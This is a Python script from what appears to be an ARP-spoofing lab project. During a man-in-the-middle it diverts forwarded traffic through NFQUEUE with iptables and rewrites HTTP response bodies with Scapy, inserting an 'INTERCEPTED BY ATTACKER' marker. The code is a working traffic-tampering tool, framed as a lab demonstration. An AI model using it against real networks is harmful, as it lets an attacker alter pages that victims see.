#!/usr/bin/env python3
"""
modify_http.py
==============
Extends the MitM by actively modifying HTTP responses in transit
using Linux NFQUEUE + Scapy. Proves an attacker can tamper with
content, not just passively sniff it.

Setup (run BEFORE this script, while arp_spoof.py is active):
  sudo iptables -I FORWARD -j NFQUEUE --queue-num 0

Teardown (run AFTER stopping this script):
  sudo iptables -F

Author : Ahmed El Euch
Project: arp-spoofing-dai-lab
Usage  : sudo python3 modify_http.py
"""

from netfilterqueue import NetfilterQueue
from scapy.all import IP, TCP, Raw

# ── What to find and replace in HTTP response bodies ──────────────────────────
FIND    = b"Internal Portal"
REPLACE = b"Internal Portal [** INTERCEPTED BY ATTACKER **]"
# ──────────────────────────────────────────────────────────────────────────────


def process(pkt):
    """
    Called for every packet queued by NFQUEUE.
    Inspects the payload, modifies if the target string is found,
    recalculates checksums, then accepts/forwards the packet.
    """
    scapy_pkt = IP(pkt.get_payload())

    if scapy_pkt.haslayer(Raw):
        load = scapy_pkt[Raw].load

        if FIND in load:
            print(f"[*] HTTP response matched — injecting modified payload")
            scapy_pkt[Raw].load = load.replace(FIND, REPLACE)

            # Force checksum recalculation
            del scapy_pkt[IP].len
            del scapy_pkt[IP].chksum
            del scapy_pkt[TCP].chksum

            pkt.set_payload(bytes(scapy_pkt))

    pkt.accept()


if __name__ == "__main__":
    print("[*] HTTP modifier active — waiting for traffic (Ctrl+C to stop)")
    print(f"[*] Replacing: {FIND.decode()!r}")
    print(f"[*] With     : {REPLACE.decode()!r}\n")

    nfq = NetfilterQueue()
    nfq.bind(0, process)
    try:
        nfq.run()
    except KeyboardInterrupt:
        print("\n[*] Stopped. Remember to flush iptables: sudo iptables -F")
